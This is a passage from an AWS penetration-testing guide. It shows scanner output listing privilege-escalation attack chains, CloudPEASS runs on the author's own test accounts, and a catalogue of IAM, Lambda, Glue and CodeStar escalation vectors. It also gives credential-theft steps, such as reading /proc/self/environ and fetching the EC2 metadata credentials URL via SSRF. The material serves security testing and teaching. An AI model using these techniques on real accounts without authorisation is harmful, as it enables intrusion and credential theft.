    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    🪣 S3 Bucket Analysis
    
    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    ⚡ Lambda Function Analysis
    
    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    🔐 KMS Key Analysis
    
      Customer managed keys: 0
    
    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    🔀 STS Role Assumption Analysis
    
    🔴 Overly Permissive (Principal: *) (1)
      • AssumeRoleXXXXX
    
    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    🔑 Secrets Manager Analysis
    
      Total secrets: 0
    
    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    🖥️  EC2 Instance Analysis
    
      Total instances: 1
      With instance profiles: 0
      SSM managed: 0
    
    ⚠️  IMDSv1 Enabled (1)
      • XXXXX-server-test
    
    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    🔗 Multi-Hop Attack Chains (6)
    
      S3 → Lambda → Secrets Exfiltration
        Principals: 1 | Steps: 3
        1. Upload malicious payload to S3 bucket with Lambda ...
        2. Lambda triggered, executes malicious code with exe...
        3. Retrieve secrets using Lambda's execution role cre...
    
      EC2 IMDSv1 → Credential Theft → Lateral Movement
        Principals: 1 | Steps: 3
        1. Access IMDS v1 endpoint to retrieve temporary cred...
        2. Use stolen credentials to assume another role...
        3. Access resources with assumed role's permissions...
    
      PassRole → Lambda Creation → Data Exfiltration
        Principals: 1 | Steps: 3
        1. Pass privileged role to Lambda service...
        2. Create Lambda function with privileged execution r...
        3. Scan all DynamoDB tables with Lambda's elevated pe...
    
      KMS Decrypt → Secrets → Database Access
        Principals: 1 | Steps: 3
        1. Decrypt data using KMS key...
        2. Retrieve database credentials from Secrets Manager...
        3. Connect to RDS database using retrieved credential...
    
      SSM Session → EC2 Instance → Cloud Credential Access
        Principals: 1 | Steps: 3
        1. Start SSM session to managed instance...
        2. Execute commands on instance to retrieve credentia...
        3. Use instance profile credentials to access AWS res...
    
    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    ⛓️  Top Attack Chains
    
    ┏━━━━━┳━━━━━━━━━━━━┳━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┳━━━━━━━━━━━━━━━━━┳━━━━━━━━┳━━━━━━━━━━━━━━━━━━━━━━┓
    ┃ #   ┃ Severity   ┃ Title                          ┃ Path            ┃ Risk   ┃ Principal            ┃
    ┡━━━━━╇━━━━━━━━━━━━╇━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━╇━━━━━━━━━━━━━━━━━╇━━━━━━━━╇━━━━━━━━━━━━━━━━━━━━━━┩
    │ 1   │ CRITICAL   │ 🔗 S3 → Lambda → Secrets       │ s3 → lambda →   │ 100    │ Auditor              │
    │     │            │ Exfi..                         │ secretsmanager  │        │                      │
    │     │            │                                │ →               │        │                      │
    │     │            │                                │ secretsmanager  │        │                      │
    │ 2   │ CRITICAL   │ 🔗 EC2 IMDSv1 → Credential     │ ec2 → sts → iam │ 100    │ Auditor              │
    │     │            │ Th..                           │ → iam           │        │                      │
    │ 3   │ CRITICAL   │ 🔗 PassRole → Lambda           │ iam → lambda →  │ 100    │ Auditor              │
    │     │            │ Creation..                     │ lambda →        │        │                      │
    │     │            │                                │ dynamodb        │        │                      │
    │ 4   │ CRITICAL   │ 🔗 SSM Session → EC2           │ ec2 → ec2 → ec2 │ 100    │ Auditor              │
    │     │            │ Instance..                     │ → iam           │        │                      │
    │ 5   │ CRITICAL   │ 🔗 Public S3 → Sensitive       │ s3 → s3 → s3 →  │ 93     │ Auditor              │
    │     │            │ Data..                         │ s3              │        │                      │
    │ 6   │ CRITICAL   │ Attach Policy via iam          │ iam → iam       │ 87     │ Auditor              │
    │ 7   │ CRITICAL   │ Assume Role via sts            │ sts → iam       │ 87     │ Testuser2            │
    │ 8   │ CRITICAL   │ Attach Policy via iam          │ iam → iam       │ 87     │ AssumeRoleXXXXX      │
    │ 9   │ HIGH       │ 🔗 KMS Decrypt → Secrets →     │ kms →           │ 82     │ Auditor              │
    │     │            │ Da..                           │ secretsmanager  │        │                      │
    │     │            │                                │ → rds → rds     │        │                      │
    └─────┴────────────┴────────────────────────────────┴─────────────────┴────────┴──────────────────────┘
    
    ╭──────────────────────────────────────────────────────╮
    │ ⚠️  8 CRITICAL findings require immediate attention! │
    ╰──────────────────────────────────────────────────────╯
      
    ****************************************************************************
    
    ┌──(venv2)─(kali㉿kali)-[~/Documents/Tools/Cloud-AWS/heimdall-main]
    └─$ heimdall iam detect-privesc --region us-east-2
    
    🔐 Heimdall Privilege Escalation Detector (v0.2.0)
    
    Phase 2A-1: Permission-Aware Analysis
    
    Using AWS profile: default
    Using AWS region: us-east-2
    ✓ Scanned 5 IAM roles
    ✓ Scanned 3 IAM users
    ✓ Built trust graph with 12 nodes, 5 edges
    ✓ Detected 59 direct privilege escalation opportunities
    <SNIP>
    ```

#### 2.4.2 Discover privilege escalation paths with the tool 'CloudPEASS'

- [CloudPEASS](https://github.com/peass-ng/CloudPEASS) 
  - AWSPEAS enumerates the current AWS principal's permissions and highlights privilege-escalation and sensitive-access opportunities while leaving the target unchanged.
  - It never calls AWS create, update, delete, invoke, run, start, send, or execute operations.
  - AWSPEAS uses three permission-free-or-read-only fallbacks:
    - IAM policy reads:
      - Reads the current user or role, all paginated inline/attached/group policies, managed-policy default versions, resource scopes, conditions, explicit denies, NotAction, NotResource, and permissions boundaries.
      - If granular calls are blocked, it tries GetAccountAuthorizationDetails independently.
    - IAM simulation:
      - If policy visibility is partial, empty, conditional, or boundary-limited, it tries SimulatePrincipalPolicy.
      - Simulation is read-only and does not execute the tested actions. Because AWS otherwise evaluates resource-scoped actions against *, AWSPEAS uses explicitly supplied --resource-arn values and safely discovered Secrets Manager ARNs for a second resource-specific pass.
      - Assumed-role sessions are resolved to their IAM role ARN when IAM permits it. The AWS action catalog falls back to installed botocore models when the online AWS catalog is unavailable.
    - Live read-only probes:
      - If both methods above are incomplete, AWSPEAS tests read command families (List, Get, Describe, BatchGet, Head, Lookup, and Search) plus individually reviewed operations from other prefixes, such as FilterLogEvents, Scan, SelectResourceConfig, CheckNoPublicAccess, and ValidateTemplate. A prefix alone does not make an operation safe: calls that change resources or start jobs remain excluded. 
      - The AWS CLI is optional unless this fallback is needed. Help parsing supports plain, groff, and Unicode bullet formats, with botocore service models as an OS-independent fallback.
      - Inventory reads run before dependent reads; successful JSON responses supply bounded resource IDs and other required parameters for later reads in the same service.
      - This can confirm permissions that fabricated IDs cannot test. Large inventory and newly added scan probes use small, validated page sizes or one-item limits, and disable CLI auto-pagination where needed. AWSPEAS keeps only selected identifiers, redacts them from probe logs, and retains the existing dummy-ID fallback. For WorkMail and the WorkSpaces family, AWSPEAS can also recover option-matched resource IDs from successful CloudTrail history; failed-event parameters are rejected to prevent false-positive feedback loops.
      - Use --aws-services to limit requests or --bruteforce-always to check for resource-policy access even after complete IAM reads.
    ```
    ----------------
    Install via PIP
    ----------------
    $ virtualenv -p python3 venv  
    $ source venv/bin/activate
    $ pip install -r requirements.txt
    ```
    ```
    -----
    Help 
    -----
    
     ┌──(venv)─(kali㉿kali)-[~/Documents/Tools/Cloud-AWS/CloudPEASS]
     └─$ python3 AWSPEAS.py --help
     usage: AWSPEAS.py [-h] [--profile PROFILE | --access-key-id ACCESS_KEY_ID] [--secret-access-key SECRET_ACCESS_KEY]
                       [--session-token SESSION_TOKEN] [--region REGION] [--out-json-path OUT_JSON_PATH] [--no-update-rules] [--threads THREADS]
                       [--debug] [--aws-services AWS_SERVICES] [--resource-arn RESOURCE_ARN] [--skip-iam-policies] [--skip-simulation]
                       [--skip-bruteforce] [--bruteforce-always] [--skip-managed-policies-guess] [--no-ask]
     
     Enumerate the current AWS principal's permissions using read-only methods.
     Fallback order: IAM policy reads -> IAM simulation -> live read-only CLI probes.
     No AWS create/update/delete/invoke/run/start/send/execute operation is performed.
     
     options:
       -h, --help            show this help message and exit
       --profile PROFILE     AWS profile (otherwise use the normal AWS credential chain)
       --access-key-id ACCESS_KEY_ID
                             AWS access key ID (prefer environment variables when possible)
       --secret-access-key SECRET_ACCESS_KEY
                             AWS secret access key; required with --access-key-id
       --session-token SESSION_TOKEN
                             AWS session token for temporary explicit credentials
       --region REGION       Region for regional probes (session/env region, then us-east-1)
       --out-json-path OUT_JSON_PATH
                             Write JSON analysis results to this local path
       --no-update-rules     Use bundled permission rules without downloading updates
       --threads THREADS     Concurrent read-only calls (default: 10)
       --debug               Show failed calls and unhandled probe responses
       --aws-services AWS_SERVICES
                             Comma-separated services for live probes, for example: s3,ec2,lambda,iam
       --resource-arn RESOURCE_ARN
                             Known ARN to test with resource-specific IAM simulation; repeat the option or pass comma-separated ARNs
       --skip-iam-policies   Skip identity-policy enumeration
       --skip-simulation     Skip IAM SimulatePrincipalPolicy
       --skip-bruteforce     Skip live read-only API probes
       --bruteforce-always   Run live read-only probes even when policy enumeration is complete
       --skip-managed-policies-guess
                             Skip public-dataset managed-policy inference after live probes
       --no-ask              Do not prompt; use defaults (but stop safely on possible canary credentials)

    ```
    ```
    -----------------------------------------------------------------------------
    Test/PoC in my AWS test environment with a high-privileged account 'Auditor'
    -----------------------------------------------------------------------------

     ┌──(venv)─(kali㉿kali)-[~/Documents/Tools/Cloud-AWS/CloudPEASS]
     └─$ python3 AWSPEAS.py --access-key-id AKXXXXXXXXXXXX --secret-access-key XXXXXXXXXXXXXXXXXXXXX --region us-east-2 --out-json-path aws-auditor-account-peass-results.json
     
     Starting CloudPEASS analysis for AWS...
     [i] If you want to learn cloud hacking, check out the trainings at https://training.hacktricks.xyz
     
     Getting information about your principal...
     Account ID: 489XXXXXXXXX
     Current Principal ARN: arn:aws:iam::489XXXXXXXXX:user/Auditor
     Principal Type: user
     Principal Name: Auditor
     Region used for regional probes: us-east-2
     Possible canary: False
     
     Getting all your permissions...
     [1/3] Reading identity policies (granular APIs, then account-snapshot fallback)...
     IAM policy visibility: complete; 9 policy document(s), 19 allowed action pattern(s), 0 explicit deny pattern(s).
     [2/3] Trying IAM simulation (read-only; it does not execute actions)...
     Simulating 23201 actions in 233 read-only batches (catalog: AWS Policy Generator)...
     Simulating permissions: 100%|████████████████████████████████████████████████████████████████████████████████| 232/232 [01:57<00:00,  1.98it/s]
     [3/3] Earlier methods were complete; live probes are not needed.
     Permissions boundary detected: arn:aws:iam::aws:policy/SecurityAudit
     Conditional policies detected (StringEquals).
     Note: A permissions boundary is present. Static identity-policy allows are candidates; effective access is their intersection with the boundary.
     Note: Simulator context values were unavailable for: iam:AWSServiceName
     
     Found 4 resources with a total of 3414 permissions.
     Analyzing Permissions: 100%|█████████████████████████████████████████████████████████████████████████████████████| 4/4 [00:00<00:00, 59.55it/s]
     
     Detailed Analysis Results:
     
     Legend:
       Critical Permissions - Direct or nearly self-sufficient privilege grants, identity takeover or privileged execution.
       High Permissions - Sensitive data/secret access or attacks that depend on additional grants or target context.
       Medium Permissions - Availability/integrity disruption, telemetry tampering, operational changes or incomplete prerequisites.
       Low/Other Permissions - Less interesting permissions.
     
     Resources: arn:aws:iam::489XXXXXXXXX:root
     Evidence: IAM policy simulator
     Critical (0): none
     High (73): airflow-serverless:GetWorkflow, airflow-serverless:GetWorkflowRun, apprunner:DescribeService, appsync:ListApiKeys, autoscaling:DescribeLaunchConfigurations, batch:DescribeJobDefinitions, bedrock-agentcore:GetApiKeyCredentialProvider, bedrock-agentcore:GetOauth2CredentialProvider, bedrock-agentcore:GetPaymentCredentialProvider, bedrock-agentcore:GetTokenVault, bedrock-agentcore:ListApiKeyCredentialProviders, bedrock-agentcore:ListOauth2CredentialProviders, bedrock-agentcore:ListPaymentCredentialProviders, chime:ListAttendees, chime:ListChannelMessages, chime:ListVoiceConnectorTerminationCredentials, cloudfront:GetDistribution, cloudfront:GetDistributionConfig, cloudfront:GetFunction, cloudfront:GetStreamingDistributionConfig, cloudfront:ListDistributions, cloudtrail:LookupEvents, cloudwatch:GetDashboard, codebuild:BatchGetProjects, codebuild:ListSourceCredentials, codedeploy:ListGitHubAccountTokenNames, codepipeline:GetJobDetails, codepipeline:GetPipeline, codepipeline:GetPipelineExecution, cognito-idp:DescribeIdentityProvider
    ... 23 more high permission(s); use --out-json-path for the complete list.
     Medium (35): access-analyzer:CheckAccessNotGranted, access-analyzer:CheckNoNewAccess, access-analyzer:CheckNoPublicAccess, access-analyzer:ValidatePolicy, acm:SearchCertificates, aws-external-anthropic:CallWithBearerToken, bedrock-agentcore:GatewayGetWebACLForResource, bedrock-agentcore:GatewayListResourcesForWebACL, bedrock-mantle:CallWithBearerToken, bedrock:CheckIngestedDocumentAcl, bedrock:ExportAutomatedReasoningPolicyVersion, bedrock:ValidateFlowDefinition, braket:SearchJobs, braket:SearchQuantumTasks, cleanrooms:PreviewPrivacyImpact, config:DeliverConfigSnapshot, config:SelectAggregateResourceConfig, config:SelectResourceConfig, datapipeline:EvaluateExpression, datapipeline:QueryObjects, datapipeline:ValidatePipelineDefinition, ec2:SearchLocalGatewayRoutes, ec2:SearchTransitGatewayMulticastGroups, ec2:SearchTransitGatewayRoutes, ecr:BatchCheckLayerAvailability, events:TestEventPattern, iam:GenerateCredentialReport, iam:GenerateServiceLastAccessedDetails, iam:SimulateCustomPolicy, iam:SimulatePrincipalPolicy, identitystore:IsMemberInGroups, inspector:PreviewAgents, sdb:DomainMetadata, sns:CheckIfPhoneNumberIsOptedOut, support-console:CheckSubscription
     Low/other (3287): a4b:ListSkills, access-analyzer:GetAccessPreview, access-analyzer:GetAnalyzedResource, access-analyzer:GetAnalyzer, access-analyzer:GetArchiveRule, access-analyzer:GetFinding, access-analyzer:GetFindingRecommendation, access-analyzer:GetFindingsStatistics, access-analyzer:GetGeneratedPolicy, access-analyzer:ListAccessPreviewFindings, access-analyzer:ListAccessPreviews, access-analyzer:ListAnalyzedResources, access-analyzer:ListAnalyzers, access-analyzer:ListArchiveRules, access-analyzer:ListFindings, access-analyzer:ListPolicyGenerations, access-analyzer:ListTagsForResource, account-access:GetApplication, account-access:GetEntitlement, account-access:ListApplications, account-access:ListEntitlements, account-access:ListTagsForResource, 
       ... 3237 more low/other permission(s); use --out-json-path for the complete list.
     
     --------------------------------------------------------------------------------
     
     Resources: arn:aws:iam::489XXXXXXXXX:role/AssumeRoleTest
     Evidence: IAM policies
     Critical (1): sts:AssumeRole
     High (0): none
     Medium (0): none
     Low/other (0): none
     
     --------------------------------------------------------------------------------
     
     Resources: arn:aws:iam::489XXXXXXXXX:user/*
     Evidence: IAM policies
     Critical (2): iam:AttachRolePolicy, iam:AttachUserPolicy
     High (0): none
     Medium (0): none
     Low/other (0): none
     
     --------------------------------------------------------------------------------
     
     Resources: arn:aws:iam::489XXXXXXXXX:root
     Evidence: IAM policies
     Critical (7): *, autoscaling:*, cloudwatch:*, ec2:*, elasticloadbalancing:*, s3-object-lambda:*, s3:*
     High (3): s3-object-lambda:Get*, s3:Get*, s3:ListBucket
     Medium (1): iam:CreateServiceLinkedRole
     Low/other (5): s3-object-lambda:List*, s3:Describe*, s3:HeadBucket, s3:List*, s3:ListAllMyBuckets
     
     --------------------------------------------------------------------------------
     
     Analysis completed successfully!
     
    ```
    ```
    -------------------------------------------------------------------------------
    Test/PoC in my AWS test environment with a low-privileged account 'Testuser'
    -------------------------------------------------------------------------------

     ┌──(venv)─(kali㉿kali)-[~/Documents/Tools/Cloud-AWS/CloudPEASS]
     └─$ python3 AWSPEAS.py --access-key-id AKXXXXXXXXXXX --secret-access-key XXXXXXXXXXXXXXXXXXXX --region us-east-2  --out-json-path aws-testuser-account-peass-results.json
     
     Starting CloudPEASS analysis for AWS...
     [i] If you want to learn cloud hacking, check out the trainings at https://training.hacktricks.xyz
     
     Getting information about your principal...
     Account ID: 489XXXXXXXXX
     Current Principal ARN: arn:aws:iam::489XXXXXXXXX:user/Testuser
     Principal Type: user
     Principal Name: Testuser
     Region used for regional probes: us-east-2
     Possible canary: False
     
     Getting all your permissions...
     [1/3] Reading identity policies (granular APIs, then account-snapshot fallback)...
     Some granular IAM reads were denied or unavailable; trying GetAccountAuthorizationDetails as an independent fallback...
     IAM policy visibility: none; 0 policy document(s), 0 allowed action pattern(s), 0 explicit deny pattern(s).
     [2/3] Trying IAM simulation (read-only; it does not execute actions)...
     Simulating 23201 actions in 233 read-only batches (catalog: AWS Policy Generator)...
     IAM simulation is not authorized (AccessDenied); skipping the remaining 232 batch(es).
     [3/3] Trying live read-only AWS API probes. No create, update, delete, invoke, run, start, send, or execute operations are used.
     Starting permission enumeration...
     Getting commands to test: 100%|██████████████████████████████████████████████████████████| 412/412 [02:11<00:00,  3.14it/s]
     Discovering resource IDs:  24%|██████████████████████████████████▌   | 558/2289 [03:21<12:12,  2.36it/s][+] Read access (confirmed): dynamodb describe-endpoints (/usr/bin/aws --cli-connect-timeout 5 --cli-read-timeout 10 --region us-east-2 dynamodb describe-endpoints) (dynamodb:DescribeEndpoints)
     Discovering resource IDs:  34%|████████████████████████████████████████████████▍  | 780/2289 [04:47<10:41,  2.35it/s][+] Read access (confirmed): elasticbeanstalk describe-applications (/usr/bin/aws --cli-connect-timeout 5 --cli-read-timeout 10 --region us-east-2 elasticbeanstalk describe-applications) (elasticbeanstalk:DescribeApplications)
     Discovering resource IDs:  34%|████████████████████████████████████████████████▋ | 784/2289 [04:48<06:58,  3.59it/s][+] Read access (confirmed): elasticbeanstalk describe-application-versions (/usr/bin/aws --cli-connect-timeout 5 --cli-read-timeout 10 --region us-east-2 elasticbeanstalk describe-application-versions) (elasticbeanstalk:DescribeApplicationVersions)
     <SNIP>
     
     [+] Permission enumeration completed.
     Response-derived IDs confirmed 0 read probe(s) in 4 bounded attempt(s).
     Try public managed-policy inference from the read permissions found? (Y/n): n
     Note: Could not enumerate simulator context keys; conditional results may be incomplete.
     IAM fallback summary: 7 read call(s) failed (7 authorization failure(s)); other methods continued where possible.
     
     Found 1 resources with a total of 46 permissions.
     Analyzing Permissions: 100%|██████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████| 1/1 [00:00<00:00,  3.25it/s]
     Results saved to aws-testuser-account-peass-results.json
     
     Detailed Analysis Results:
     
     Legend:
       Critical Permissions - Direct or nearly self-sufficient privilege grants, identity takeover or privileged execution.
       High Permissions - Sensitive data/secret access or attacks that depend on additional grants or target context.
       Medium Permissions - Availability/integrity disruption, telemetry tampering, operational changes or incomplete prerequisites.
       Low/Other Permissions - Less interesting permissions.
     
     Resources: arn:aws:iam::489XXXXXXXXX:root
     Evidence: live read-only probes
     Critical (0): none
     High (0): none
     Medium (1): s3:Ls
     Low/other (45): backup:ListTags, bedrock:GetProvisionedModelThroughput, cloud9:DescribeEnvironmentStatus, cloud9:DescribeEnvironments, configure:List, configure:ListProfiles, dynamodb:DescribeEndpoints, elasticbeanstalk:DescribeApplicationVersions, elasticbeanstalk:DescribeApplications, elasticbeanstalk:DescribeEnvironments, elasticbeanstalk:DescribeEvents, elasticbeanstalk:ListAvailableSolutionStacks, elasticbeanstalk:ListPlatformVersions, iam:GetAccountPasswordPolicy, kms:DescribeKey, kms:GetKeyPolicy, kms:GetKeyRotationStatus, kms:GetPublicKey, kms:ListGrants, kms:ListKeyPolicies, kms:ListKeyRotations, kms:ListResourceTags, kms:ListRetirableGrants, quicksight:DescribeDataSet, quicksight:DescribeDataSetPermissions, quicksight:DescribeDataSetRefreshProperties, quicksight:DescribeFolder, quicksight:DescribeFolderPermissions, quicksight:DescribeFolderResolvedPermissions, quicksight:DescribeIngestion, quicksight:DescribeRefreshSchedule, quicksight:DescribeVPCConnection, quicksight:ListFolderMembers, quicksight:ListIngestions, quicksight:ListRefreshSchedules, quicksight:ListVPCConnections, redshift-serverless:GetCustomDomainAssociation, redshift-serverless:GetNamespace, redshift-serverless:GetWorkgroup, route53:GetCheckerIpRanges, route53:GetGeoLocation, route53:ListGeoLocations, s3:ListAllMyBuckets, sts:GetCallerIdentity, workspaces:DescribeTags
     
     --------------------------------------------------------------------------------
     
     Analysis completed successfully!

     ```   
#### 2.4.3 Examples of known privesc attack vectors in AWS (IAM, Lambda, Glue, CodeStar)

###### Privilege escalation - Abusing IAM permissions

- IAM Permissions on Other Users  
  - The following user account and group permissions can all be used to escalate privileges:
      + <i/> iam:CreateAccessKey </i>
      + <i/> iam:CreateLoginProfile </i>
      + <i/> iam:UpdateLoginProfile </i>
      + <i/> iam:AddUserToGroup </i>  
  - Using a blacklist instead of a whitelist approach could leave the door open for users to escalate their privileges. This is especially true if a wildcard is used under the Resource section, because that means the user can take these actions for any group, policy, role, or other user account. Some ways that these permissions could allow privilege escalation include:
      + A user adding their own account to an Admin group
      + A user creating a new API key for a more privileged user account
      + A user updating the account password for a more privileged user account
     
- IAM Permissions on Policies
  - The following policy permissions can lead to privilege escalation:
      + <i/> iam:CreatePolicyVersion </i>
      + <i/> iam:SetDefaultPolicyVersion </i>
      + <i/> iam:AttachUserPolicy </i>
      + <i/> iam:AttachGroupPolicy </i>
      + <i/> iam:AttachRolePolicy </i>
      + <i/> iam:PutUserPolicy </i>
      + <i/> iam:PutGroupPolicy </i>
      + <i/> iam:PutRolePolicy </i>
  - The permission to create a new policy version allows a user to completely replace the permissions in a policy. If this policy applies to them, this opens the door for the user to just assign themselves full AWS administrative privileges. Attaching a policy or creating a new policy for a user, group, or role can similarly increase the permissions applied to the user.

- IAM policies or trust relationships misconfiguration
  - Overly permissive trust policies <i/>(The trust policy specifies which principals are allowed to use the role - Synonym for AssumeRolePolicy)</i>
      + If a role’s trust policy allows any principal (user, role, or account) to assume it, someone with lower privileges could gain access to a more powerful role.
      + Example:  A role intended for administrators trusts “any AWS principal” instead of a specific role or account. 
  - Wildcard permissions in IAM policies
      + If a user or role has permissions like 'sts:AssumeRole' with wildcards, they may be able to assume roles that grant more privileges than intended.

- IAM - Updating an AssumeRolePolicy
  - The 'iam:UpdateAssumeRolePolicy' permission provides an entity with the ability to change a role’s AssumeRolePolicy. So, if a user is not included in this policy but they have the ability to update it, they can just add their user account to the AssumeRolePolicy and consequently assume the role. Depending on the permissions associated with the role, this could provide a path for privilege escalation.
   
- IAM - 'iam:PassRole:*'
  - The 'iam:PassRole' permission allows a user to pass a role to an AWS entity. Passing roles is a crucial element in AWS permissions and resource management. For instance, when deploying an application to AWS, the application may need to perform certain actions on the back end, such as accessing databases or running Lambda functions. In order to allow the application to access these AWS services, you pass a role to it that contains the necessary permissions.
  - Problems with the 'iam:PassRole' permission occur when there is no defined role or set of roles that the principal is allowed to pass. For instance, policies that allow the use of iam:PassRole on wildcard resources (iam:PassRole:*). In effect, this allows the user to pass any role that exists in the environment, including any existing privileged roles. This may open up the possibility for a user to pass a privileged role to an AWS resource or service, and then use that resource or service to perform privileged actions.

###### Privilege escalation - Abusing LAMBDA permissions

- LAMBDA - 'lambda:UpdateFunctionCode' and 'lambda:UpdateFunctionConfiguration'
  - With access to the 'lambda:UpdateFunctionCode' permission, an adversary can modify an existing Lambda function's code. This would allow them to gain access to the privileges of the associated IAM role the next time the function is executed. The risk here depends on the permissions with which the Lambda function operates.

- LAMBDA - 'lambda:UpdateFunctionConfiguration'
  - With access to the lambda:UpdateFunctionConfiguration permission, an adversary can modify an existing Lambda function's configuration to add a new Lambda Layer. This Layer would then override an existing library and allow an adversary to execute malicious code under the privilege of the role associated with the Lambda function.

###### Privilege escalation - Abusing GLUE permissions

- GLUE - 'glue:UpdateDevEndpoint' and 'glue:GetDevEndpoint'
  - The permission to modify a Glue development endpoint (glue:UpdateDevEndpoint) can lead to privilege escalation because a user might, for example, change the SSH key associated with an endpoint so they can then log into the system and use it to perform privileged actions (i.e, gain access to IAM credentials associated with the role attached to the glue endpoint). Again, the risk depends on the permissions assigned to the endpoint.
    - Though not required, it may be helpful to have the glue:GetDevEndpoint permission as well, if the existing endpoint cannot be identified via other means.

###### Privilege escalation - Abusing CODESTAR permissions

- CODESTAR - 'codestar:CreateProject' and 'codestar:AssociateTeamMember'
  - With access to the 'codestar:CreateProject' and 'codestar:AssociateTeamMember' permissions, an adversary can create a new CodeStar project and associate themselves as an Owner of the project. This will attach a new policy to the user that provides access to a number of permissions for AWS services. This is most useful for further enumeration as it gives access to 'lambda:List*', 'iam:ListRoles', 'iam:ListUsers', and more.

###### Privilege escalation - Abusing CloudFormation permissions

- CloudFormation and Data Pipeline may be used for privesc if the user has the 'iam:PassRole' permission.

----------------

### III. AWS PENETRATION TESTING

#### 3.1. AWS CUSTOMER SUPPORT AND SERVICE POLICY FOR PENETRATION TESTING

Link - https://aws.amazon.com/pt/security/penetration-testing/

- AWS customers are welcome to carry out security assessments or penetration tests of their AWS infrastructure without prior approval for the services listed in the next section under “Permitted Services.” Additionally, AWS permits customers to host their security assessment tooling within the AWS IP space or other cloud provider for on-prem, in AWS, or third party contracted testing. All security testing that includes Command and Control (C2) requires prior approval.
- Note: Customers are not permitted to conduct any security assessments of AWS infrastructure or the AWS services themselves. If you discover a security issue within any of the AWS services observed in your security assessment, please contact AWS Security immediately.

- Permitted Services
  - Amazon EC2 instances, WAF, NAT Gateways, and Elastic Load Balancers
  - Amazon RDS
  - Amazon CloudFront
  - Amazon Aurora
  - Amazon API Gateways
  - AWS AppSync
  - AWS Lambda and Lambda Edge functions
  - Amazon Lightsail resources
  - Amazon Elastic Beanstalk environments
  - Amazon Elastic Container Service
  - AWS Fargate
  - Amazon OpenSearch Service
  - Amazon FSx
  - Amazon Transit Gateway

- Prohibited Activities  
  <i/> Customers seeking to test non approved services will need to work directly with AWS Support or your account representative.</i> 
  - DNS zone walking via Amazon Route 53 Hosted Zones
  - DNS hijacking via Route 53
  - DNS Pharming via Route 53
  - Denial of Service (DoS), Distributed Denial of Service (DDoS),
  - Simulated DoS, Simulated DDoS (These are subject to the DDoS Simulation Testing policy Port flooding
  - Protocol flooding
  - Request flooding (login request flooding, API request flooding)
  - S3 bucket takeover
  - Subdomain Takeover

- Prohibited Services for Outbound Penetration Testing
  - Amazon API Gateway

────────────────────────────────

#### 3.2. AWS PENTEST METHODOLOGY 

#### 3.2.1. Usefull resources
  - https://hackingthe.cloud/aws/general-knowledge/aws_cli_tips_and_tricks/
  - https://github.com/swisskyrepo/InternalAllTheThings/tree/main/docs/cloud/aws
  - https://pentestbook.six2dez.com/enumeration/cloud/aws
  - https://github.com/CyberSecurityUP/Awesome-Cloud-PenTest
  - https://github.com/CyberSecurityUP/Cloud-Security-Attacks
  - https://www.hackerone.com/knowledge-center/penetration-testing-aws-practical-guide
  - https://github.com/dafthack/CloudPentestCheatsheets/blob/master/cheatsheets/AWS.md

    
#### 3.2.2. Classic AWS penetration testing methodology

  - **STEP 1 - External reconnaissance and discovery without AWS credentials** 
    > Objective: Discover the AWS attack surface without possessing AWS credentials.
    + Use tools like:
      + [S3_objects_check](https://github.com/nccgroup/s3_objects_check)
      + [S3Scanner](https://github.com/sa7mon/S3Scanner) 
      + [Cloud_enum](https://github.com/initstring/cloud_enum)
      + ...
    + Identify publicly exposed AWS assets and services.
    + Enumerate public S3 buckets and exposed storage resources.
    + Identify exposed application endpoints hosted on AWS.
    + Discover AWS account identifiers where publicly available.
    + Identify exposed EC2 services and network interfaces.
    + Identify publicly accessible ECR repositories.
    + Discover exposed API Gateway endpoints.
    + Identify leaked AWS credentials in public repositories and code repositories.
    + Identify exposed configuration files and application secrets.
    + Identify publicly accessible Lambda function endpoints.
    + Review DNS records and AWS-related infrastructure.
    + Discover and loot public S3 Buckets
    + Discover and loot public Amazon Elastic Block Store (EBS) snapshots
    + Discover and loot public Amazon Machine Images (AMIs)
    + Detect Public Resource Exposure via Session Policy Error Messages
    + ...

  - **STEP 2 - Gaining Access**
    > Objective: Obtain and validate the first AWS credentials.
    + Find clear-text AWS credentials hardcoded in a config file, a script, or log files stored in:
      + unprotected S3 buckets
      + unprotected Amazon Machine Images (AMIs) 
      + unprotected Github / Gitlab / JFrog repositories
      + ...
    + Abuse an insecure AssumeRole trust policy
      + Enumerate exposed ARNs from public sources (e.g., it could be leaked in code, GitHub, CI logs, Web responses, etc)
      + Test whether the target account’s trust policies allows us to assume it
      + Observe whether AWS returns temporary credentials
    + Steal IAM Credentials and Event Data from Lambda
      + In Lambda, IAM credentials are passed into the function via environment variables. The benefit for the adversary is that these credentials can be leaked via file read
        vulnerabilities such as XML External Entity attacks or SSRF that allows the file protocol. This is because "everything is a file".
      + IAM credentials can be accessed via reading /proc/self/environ.
    + Steal EC2 Metadata Credentials via SSRF
      + If the EC2 instance is configured to use the default instance metadata service version 1, it is possible to steal IAM credentials from the instance without getting
        code execution on it.
      + This can be done by abusing existing applications running on the host. By exploiting common vulnerabilities such as server side request forgery (SSRF) or XML external
        entity (XXE) flaws, an adversary can coerce an application running on the host to retrieve those IAM credentials.
        (http://169.254.169.254/latest/meta-data/iam/security-credentials/<xxx>)
    + Find and exploit a critical vulnerability (e.g., webshell upload) on a Website hosted on a EC2 Windows or Linux VM  
      then found AWS credentials hardcoded in a config file, a script, or log files stored on the EC2 VM  
    + Identify leaked AWS access keys in source code, repositories, and configuration files.
    + Identify AWS credentials stored in CI/CD pipelines or exposed on compromised developer workstations.
    + Identify credentials exposed through misconfigured applications.
